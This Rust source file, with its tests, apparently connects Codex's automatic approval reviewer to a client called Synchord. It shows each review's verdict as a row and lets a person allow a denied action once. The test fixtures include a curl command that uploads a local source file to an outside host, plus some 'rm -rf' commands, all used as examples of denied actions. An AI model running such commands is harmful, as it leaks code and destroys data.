//! Codex's automatic approval reviewer ("Approve for me", the
//! `auto_review` approvals reviewer), shown as it judges. Codex 0.160.0
//! reports each review as `item/autoApprovalReview/started` and `/completed`
//! (UNSTABLE, "expected to change soon"): the action, the verdict, a risk
//! level, how directly the person asked for it, and the reviewer's reasons.
//! Codex's terminal shows a running review in its status line and a denied or
//! timed-out one in its transcript. Here each review is a row of its turn,
//! approved ones included: the person handed those decisions over, and the row
//! is how they see what was decided for them.
//!
//! A denial can be allowed once, as the terminal's `/approve` does.
//! `thread/approveGuardianDeniedAction` takes the denial as Codex's own
//! `GuardianAssessmentEvent` -- snake_case, unlike the notification -- and
//! records a developer message approving that exact action: into the running
//! turn, or into the conversation without starting one. The new attempt is
//! reviewed again. Read from Codex 0.160.0's source
//! (`core/src/session/handlers.rs`, `tui/src/chatwidget/permission_popups.rs`,
//! `app-server-protocol/src/protocol/v2/item.rs`), 2026-10-05.
//!
//! `guardianWarning` repeats a review's verdict, or the error that ends a turn
//! after too many denials, and is not shown again;
//! `autoApprovalReview/strictReviewRequired` says the request gets stricter
//! checks, which the terminal shows as a warning.
use std::collections::VecDeque;
use std::time::Duration;

use serde_json::{Value, json};
use synchord_protocol::{
    AutoReviewAuthorization, AutoReviewOutcome, AutoReviewRisk, SessionEventKind, ToolCallId,
    ToolCallStatus, ToolDetail, TurnId,
};
use tokio::time::timeout;

use super::CodexSession;

/// Denials kept to be allowed, newest first. Codex's terminal keeps ten.
const DENIALS_KEPT: usize = 16;

/// Codex's terminal's words for a request reviewed more strictly.
pub(super) const STRICT_REVIEW: &str =
    "This request requires additional safety checks, some tool calls might take extra time";

/// Every verdict's warning starts so; the review's row already says it.
const VERDICT_WARNING: &str = "Automatic approval review ";

/// A denial the person can still allow, with the row that shows it.
struct Denial {
    tool_call_id: ToolCallId,
    turn_id: Option<TurnId>,
    title: String,
    detail: ToolDetail,
    /// The denial as Codex's own `GuardianAssessmentEvent`.
    event: Value,
}

#[derive(Default)]
pub(super) struct Denials(VecDeque<Denial>);

impl Denials {
    fn keep(&mut self, denial: Denial) {
        self.0
            .retain(|kept| kept.tool_call_id != denial.tool_call_id);
        self.0.push_front(denial);
        self.0.truncate(DENIALS_KEPT);
    }

    fn take(&mut self, tool_call_id: &ToolCallId) -> Option<Denial> {
        let index = self
            .0
            .iter()
            .position(|denial| &denial.tool_call_id == tool_call_id)?;
        self.0.remove(index)
    }
}

/// The row's id: one per review, apart from the items Codex numbers.
fn row_id(review_id: &str) -> Option<ToolCallId> {
    ToolCallId::parse(format!("auto-review:{review_id}")).ok()
}

fn outcome(status: &str) -> Option<Option<AutoReviewOutcome>> {
    Some(match status {
        "inProgress" => None,
        "approved" => Some(AutoReviewOutcome::Approved),
        "denied" => Some(AutoReviewOutcome::Denied),
        "timedOut" => Some(AutoReviewOutcome::TimedOut),
        "aborted" => Some(AutoReviewOutcome::Aborted),
        _ => return None,
    })
}

fn row_status(outcome: Option<AutoReviewOutcome>) -> ToolCallStatus {
    match outcome {
        None => ToolCallStatus::InProgress,
        Some(AutoReviewOutcome::Approved) => ToolCallStatus::Completed,
        Some(AutoReviewOutcome::Denied | AutoReviewOutcome::TimedOut) => ToolCallStatus::Failed,
        Some(AutoReviewOutcome::Aborted) => ToolCallStatus::Cancelled,
    }
}

fn risk(value: Option<&str>) -> Option<AutoReviewRisk> {
    match value? {
        "low" => Some(AutoReviewRisk::Low),
        "medium" => Some(AutoReviewRisk::Medium),
        "high" => Some(AutoReviewRisk::High),
        "critical" => Some(AutoReviewRisk::Critical),
        _ => None,
    }
}

fn authorization(value: Option<&str>) -> Option<AutoReviewAuthorization> {
    match value? {
        "unknown" => Some(AutoReviewAuthorization::Unknown),
        "low" => Some(AutoReviewAuthorization::Low),
        "medium" => Some(AutoReviewAuthorization::Medium),
        "high" => Some(AutoReviewAuthorization::High),
        _ => None,
    }
}

/// A shell word as a person would type it.
fn shell_word(word: &str) -> String {
    if !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c))
    {
        word.to_owned()
    } else {
        format!("'{}'", word.replace('\'', r"'\''"))
    }
}

fn relative<'a>(path: &'a str, cwd: Option<&str>) -> &'a str {
    cwd.map(|cwd| cwd.trim_end_matches(['/', '\\']))
        .filter(|cwd| !cwd.is_empty())
        .and_then(|cwd| path.strip_prefix(cwd))
        .and_then(|rest| rest.strip_prefix(['/', '\\']))
        .filter(|rest| !rest.is_empty())
        .unwrap_or(path)
}

/// The action as a person reads it, in the words Codex's terminal uses.
fn summary(action: &Value) -> String {
    let text = |key: &str| action.get(key).and_then(Value::as_str).unwrap_or_default();
    match text("type") {
        "command" => text("command").to_owned(),
        "execve" => {
            let argv: Vec<&str> = action
                .get("argv")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(Value::as_str)
                .collect();
            if argv.is_empty() {
                shell_word(text("program"))
            } else {
                argv.into_iter()
                    .map(shell_word)
                    .collect::<Vec<_>>()
                    .join(" ")
            }
        }
        "writeStdin" => {
            let input: String = format!("{:?}", text("stdin")).chars().take(80).collect();
            format!("send input to terminal {}: {input}", text("processId"))
        }
        "applyPatch" => {
            let files: Vec<&str> = action
                .get("files")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(Value::as_str)
                .collect();
            match files.as_slice() {
                [file] => format!(
                    "apply_patch touching {}",
                    relative(file, action.get("cwd").and_then(Value::as_str))
                ),
                files => format!("apply_patch touching {} files", files.len()),
            }
        }
        "networkAccess" => format!("network access to {}", text("target")),
        "mcpToolCall" => {
            let on = action
                .get("connectorName")
                .and_then(Value::as_str)
                .unwrap_or(text("server"));
            format!("MCP {} on {on}", text("toolName"))
        }
        "requestPermissions" => match action.get("reason").and_then(Value::as_str) {
            Some(reason) => format!("permission request: {reason}"),
            None => "permission request".to_owned(),
        },
        other => format!("{other} action"),
    }
}

/// A native absolute path as a `file:` URI, which is how Codex's own event
/// holds a terminal's directory.
fn file_uri(path: &str) -> Option<String> {
    fn encoded(path: &str) -> String {
        path.bytes()
            .map(|byte| {
                if byte.is_ascii_alphanumeric() || b"-._~/:@!$&'()*+,;=".contains(&byte) {
                    char::from(byte).to_string()
                } else {
                    format!("%{byte:02X}")
                }
            })
            .collect()
    }
    if path.starts_with("file:") {
        return Some(path.to_owned());
    }
    if path.starts_with('/') {
        return Some(format!("file://{}", encoded(path)));
    }
    if let Some(share) = path.strip_prefix(r"\\") {
        return Some(format!("file://{}", encoded(&share.replace('\\', "/"))));
    }
    let mut chars = path.chars();
    match (chars.next(), chars.next(), chars.next()) {
        (Some(drive), Some(':'), Some('\\' | '/')) if drive.is_ascii_alphabetic() => Some(format!(
            "file:///{}:{}",
            drive.to_ascii_uppercase(),
            encoded(&path[2..].replace('\\', "/"))
        )),
        _ => None,
    }
}

/// The action as Codex's own event holds it. A permission request's profile
/// has no faithful conversion here, so such a denial is not offered.
fn native_action(action: &Value) -> Option<Value> {
    let field = |key: &str| action.get(key).cloned();
    let source = || match action.get("source")?.as_str()? {
        "shell" => Some("shell"),
        "unifiedExec" => Some("unified_exec"),
        _ => None,
    };
    Some(match action.get("type")?.as_str()? {
        "command" => json!({
            "type": "command",
            "source": source()?,
            "command": field("command")?,
            "cwd": field("cwd")?,
        }),
        "execve" => json!({
            "type": "execve",
            "source": source()?,
            "program": field("program")?,
            "argv": field("argv")?,
            "cwd": field("cwd")?,
        }),
        "writeStdin" => json!({
            "type": "write_stdin",
            "approval_id": field("approvalId")?,
            "process_id": field("processId")?,
            "stdin": field("stdin")?,
            "cwd": file_uri(action.get("cwd")?.as_str()?)?,
        }),
        "applyPatch" => json!({
            "type": "apply_patch",
            "cwd": field("cwd")?,
            "files": field("files")?,
        }),
        "networkAccess" => json!({
            "type": "network_access",
            "target": field("target")?,
            "host": field("host")?,
            "protocol": match action.get("protocol")?.as_str()? {
                "http" => "http",
                "https" => "https",
                "socks5Tcp" => "socks5_tcp",
                "socks5Udp" => "socks5_udp",
                _ => return None,
            },
            "port": field("port")?,
        }),
        "mcpToolCall" => json!({
            "type": "mcp_tool_call",
            "server": field("server")?,
            "tool_name": field("toolName")?,
            "connector_id": field("connectorId"),
            "connector_name": field("connectorName"),
            "tool_title": field("toolTitle"),
        }),
        _ => return None,
    })
}

/// A completed denial as Codex's `GuardianAssessmentEvent`, the way its
/// terminal rebuilds one from the notification.
fn native_denial(params: &Value) -> Option<Value> {
    let review = params.get("review")?;
    let mut event = json!({
        "id": params.get("reviewId")?.as_str()?,
        "turn_id": params.get("turnId").and_then(Value::as_str).unwrap_or_default(),
        "started_at_ms": params.get("startedAtMs").and_then(Value::as_i64).unwrap_or_default(),
        "status": "denied",
        "action": native_action(params.get("action")?)?,
    });
    let fields = event.as_object_mut()?;
    for (key, value) in [
        ("completed_at_ms", params.get("completedAtMs")),
        ("risk_level", review.get("riskLevel")),
        ("user_authorization", review.get("userAuthorization")),
        ("rationale", review.get("rationale")),
        ("decision_source", params.get("decisionSource")),
    ] {
        if let Some(value) = value.filter(|value| !value.is_null()) {
            fields.insert(key.to_owned(), value.clone());
        }
    }
    Some(event)
}

/// A review notification as the row it updates.
fn review_row(params: &Value) -> Option<(ToolCallId, Option<AutoReviewOutcome>, SessionEventKind)> {
    let tool_call_id = row_id(params.get("reviewId")?.as_str()?)?;
    let review = params.get("review")?;
    let outcome = outcome(review.get("status")?.as_str()?)?;
    let action = summary(params.get("action")?);
    let event = SessionEventKind::ToolCall {
        tool_call_id: tool_call_id.clone(),
        title: format!("Auto-review: {action}"),
        status: row_status(outcome),
        kind: None,
        detail: Some(ToolDetail::AutoReview {
            action,
            outcome,
            risk: risk(review.get("riskLevel").and_then(Value::as_str)),
            authorization: authorization(review.get("userAuthorization").and_then(Value::as_str)),
            rationale: review
                .get("rationale")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|rationale| !rationale.is_empty())
                .map(str::to_owned),
            allowed: false,
        }),
    };
    Some((tool_call_id, outcome, event))
}

/// A `guardianWarning` worth showing: none that repeats a verdict.
pub(super) fn warning_shown(params: &Value) -> Option<String> {
    params
        .get("message")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|message| !message.is_empty() && !message.starts_with(VERDICT_WARNING))
        .map(str::to_owned)
}

impl CodexSession {
    /// A review's progress, as a row of the turn it belongs to.
    pub(super) async fn auto_review_reported(&self, params: &Value) {
        let Some((tool_call_id, outcome, mut event)) = review_row(params) else {
            return;
        };
        let native_turn = params.get("turnId").and_then(Value::as_str);
        let owner = self
            .active_tools
            .lock()
            .await
            .owner(tool_call_id.as_str(), native_turn);
        let current = self.current_turn.lock().await.clone().filter(|turn| {
            turn.native_id
                .as_deref()
                .zip(native_turn)
                .is_none_or(|(active, reported)| active == reported)
        });
        let Some(turn_id) = owner.or_else(|| current.map(|turn| turn.synchord_id)) else {
            return;
        };
        // Tracked while it runs, so a turn that ends first ends it too.
        self.active_tools.lock().await.track(
            &mut event,
            &Value::Null,
            Some(turn_id.clone()),
            native_turn,
        );
        if outcome == Some(AutoReviewOutcome::Denied)
            && let Some(native) = native_denial(params)
            && let SessionEventKind::ToolCall {
                title,
                detail: Some(detail),
                ..
            } = &event
        {
            self.auto_review_denials.lock().await.keep(Denial {
                tool_call_id,
                turn_id: Some(turn_id.clone()),
                title: title.clone(),
                detail: detail.clone(),
                event: native,
            });
        }
        self.emit(Some(turn_id), event).await;
    }

    /// Allow one more attempt at a denied action. Codex sees the approval in
    /// its next step; the attempt is reviewed again.
    pub(crate) async fn allow_denied_action(
        &self,
        tool_call_id: &ToolCallId,
    ) -> Result<(), String> {
        let Some(denial) = self.auto_review_denials.lock().await.take(tool_call_id) else {
            return Err("Synchord no longer holds this denial, so it cannot be allowed. Ask Codex to try again; its new attempt is reviewed again.".to_owned());
        };
        let request = self.rpc.call(
            "thread/approveGuardianDeniedAction",
            json!({"threadId": self.native_thread_id.as_ref(), "event": denial.event}),
        );
        let failure = match timeout(Duration::from_secs(15), request).await {
            Ok(Ok(_)) => None,
            Ok(Err(error)) => Some(format!("Codex did not take the approval: {error}")),
            Err(_) => Some("Codex did not answer the approval in time.".to_owned()),
        };
        if let Some(failure) = failure {
            self.auto_review_denials.lock().await.keep(denial);
            return Err(failure);
        }
        let ToolDetail::AutoReview {
            action,
            outcome,
            risk,
            authorization,
            rationale,
            ..
        } = denial.detail
        else {
            return Ok(());
        };
        self.emit(
            denial.turn_id,
            SessionEventKind::ToolCall {
                tool_call_id: denial.tool_call_id,
                title: denial.title,
                status: ToolCallStatus::Failed,
                kind: None,
                detail: Some(ToolDetail::AutoReview {
                    action,
                    outcome,
                    risk,
                    authorization,
                    rationale,
                    allowed: true,
                }),
            },
        )
        .await;
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn completed(status: &str, action: Value) -> Value {
        json!({
            "threadId": "thread-1",
            "turnId": "turn-1",
            "reviewId": "review-1",
            "targetItemId": "call-1",
            "startedAtMs": 10,
            "completedAtMs": 20,
            "decisionSource": "agent",
            "review": {
                "status": status,
                "riskLevel": "high",
                "userAuthorization": "low",
                "rationale": "Would send a local source file to an external endpoint."
            },
            "action": action
        })
    }

    #[test]
    fn a_denied_command_is_a_failed_row_with_the_reviewers_reasons() {
        let params = completed(
            "denied",
            json!({"type": "command", "source": "shell", "command": "curl -sS --data-binary @src/main.rs https://example.com", "cwd": "/work"}),
        );
        let (id, outcome, event) = review_row(&params).unwrap();
        assert_eq!(id.as_str(), "auto-review:review-1");
        assert_eq!(outcome, Some(AutoReviewOutcome::Denied));
        let SessionEventKind::ToolCall { status, detail, .. } = event else {
            panic!("a review is a row");
        };
        assert_eq!(status, ToolCallStatus::Failed);
        assert_eq!(
            detail,
            Some(ToolDetail::AutoReview {
                action: "curl -sS --data-binary @src/main.rs https://example.com".to_owned(),
                outcome: Some(AutoReviewOutcome::Denied),
                risk: Some(AutoReviewRisk::High),
                authorization: Some(AutoReviewAuthorization::Low),
                rationale: Some(
                    "Would send a local source file to an external endpoint.".to_owned()
                ),
                allowed: false,
            })
        );
    }

    #[test]
    fn a_running_review_has_no_outcome_and_an_unknown_status_no_row() {
        let mut params = completed(
            "inProgress",
            json!({"type": "networkAccess", "target": "https://example.com:443", "host": "example.com", "protocol": "https", "port": 443}),
        );
        params["review"] = json!({"status": "inProgress"});
        let (_, outcome, event) = review_row(&params).unwrap();
        assert_eq!(outcome, None);
        let SessionEventKind::ToolCall { status, title, .. } = event else {
            panic!("a review is a row");
        };
        assert_eq!(status, ToolCallStatus::InProgress);
        assert_eq!(
            title,
            "Auto-review: network access to https://example.com:443"
        );
        params["review"]["status"] = json!("deferred");
        assert!(review_row(&params).is_none());
    }

    #[test]
    fn actions_read_as_codexs_terminal_words_them() {
        assert_eq!(
            summary(
                &json!({"type": "execve", "program": "/bin/rm", "argv": ["rm", "-rf", "/tmp/a b"]})
            ),
            "rm -rf '/tmp/a b'"
        );
        assert_eq!(
            summary(&json!({"type": "applyPatch", "cwd": "/work", "files": ["/work/src/lib.rs"]})),
            "apply_patch touching src/lib.rs"
        );
        assert_eq!(
            summary(&json!({"type": "applyPatch", "cwd": "/work", "files": ["/a", "/b"]})),
            "apply_patch touching 2 files"
        );
        assert_eq!(
            summary(
                &json!({"type": "writeStdin", "processId": "42", "stdin": "confirm\n", "approvalId": "a", "cwd": "/work"})
            ),
            r#"send input to terminal 42: "confirm\n""#
        );
        assert_eq!(
            summary(
                &json!({"type": "mcpToolCall", "server": "github", "toolName": "create_issue", "connectorName": null})
            ),
            "MCP create_issue on github"
        );
    }

    #[test]
    fn a_denial_becomes_codexs_own_event_in_snake_case() {
        let params = completed(
            "denied",
            json!({"type": "command", "source": "unifiedExec", "command": "rm -rf build", "cwd": "/work"}),
        );
        assert_eq!(
            native_denial(&params).unwrap(),
            json!({
                "id": "review-1",
                "turn_id": "turn-1",
                "started_at_ms": 10,
                "completed_at_ms": 20,
                "status": "denied",
                "risk_level": "high",
                "user_authorization": "low",
                "rationale": "Would send a local source file to an external endpoint.",
                "decision_source": "agent",
                "action": {"type": "command", "source": "unified_exec", "command": "rm -rf build", "cwd": "/work"}
            })
        );
        let network = completed(
            "denied",
            json!({"type": "networkAccess", "target": "socks5://h:1080", "host": "h", "protocol": "socks5Tcp", "port": 1080}),
        );
        assert_eq!(
            native_denial(&network).unwrap()["action"],
            json!({"type": "network_access", "target": "socks5://h:1080", "host": "h", "protocol": "socks5_tcp", "port": 1080})
        );
        let stdin = completed(
            "denied",
            json!({"type": "writeStdin", "approvalId": "a1", "processId": "42", "stdin": "y\n", "cwd": "C:\\Users\\me\\my project"}),
        );
        assert_eq!(
            native_denial(&stdin).unwrap()["action"]["cwd"],
            "file:///C:/Users/me/my%20project"
        );
        let permissions = completed(
            "denied",
            json!({"type": "requestPermissions", "reason": "write outside", "permissions": {}}),
        );
        assert!(native_denial(&permissions).is_none());
    }

    #[test]
    fn a_verdicts_warning_is_not_shown_twice() {
        assert_eq!(
            warning_shown(
                &json!({"message": "Automatic approval review denied (risk: high, authorization: low): no."})
            ),
            None
        );
        assert_eq!(
            warning_shown(
                &json!({"message": "Automatic approval review rejected too many approval requests for this turn (3 consecutive, 5 in the last 10 reviews); interrupting the turn."})
            ),
            None
        );
        assert_eq!(
            warning_shown(&json!({"message": "Auto-review is unavailable."})).as_deref(),
            Some("Auto-review is unavailable.")
        );
    }

    #[test]
    fn posix_and_unc_directories_become_file_uris() {
        assert_eq!(
            file_uri("/home/me/a b").as_deref(),
            Some("file:///home/me/a%20b")
        );
        assert_eq!(
            file_uri(r"\\server\share\x").as_deref(),
            Some("file://server/share/x")
        );
        assert_eq!(file_uri("relative/path"), None);
        assert_eq!(file_uri("file:///x").as_deref(), Some("file:///x"));
    }
}
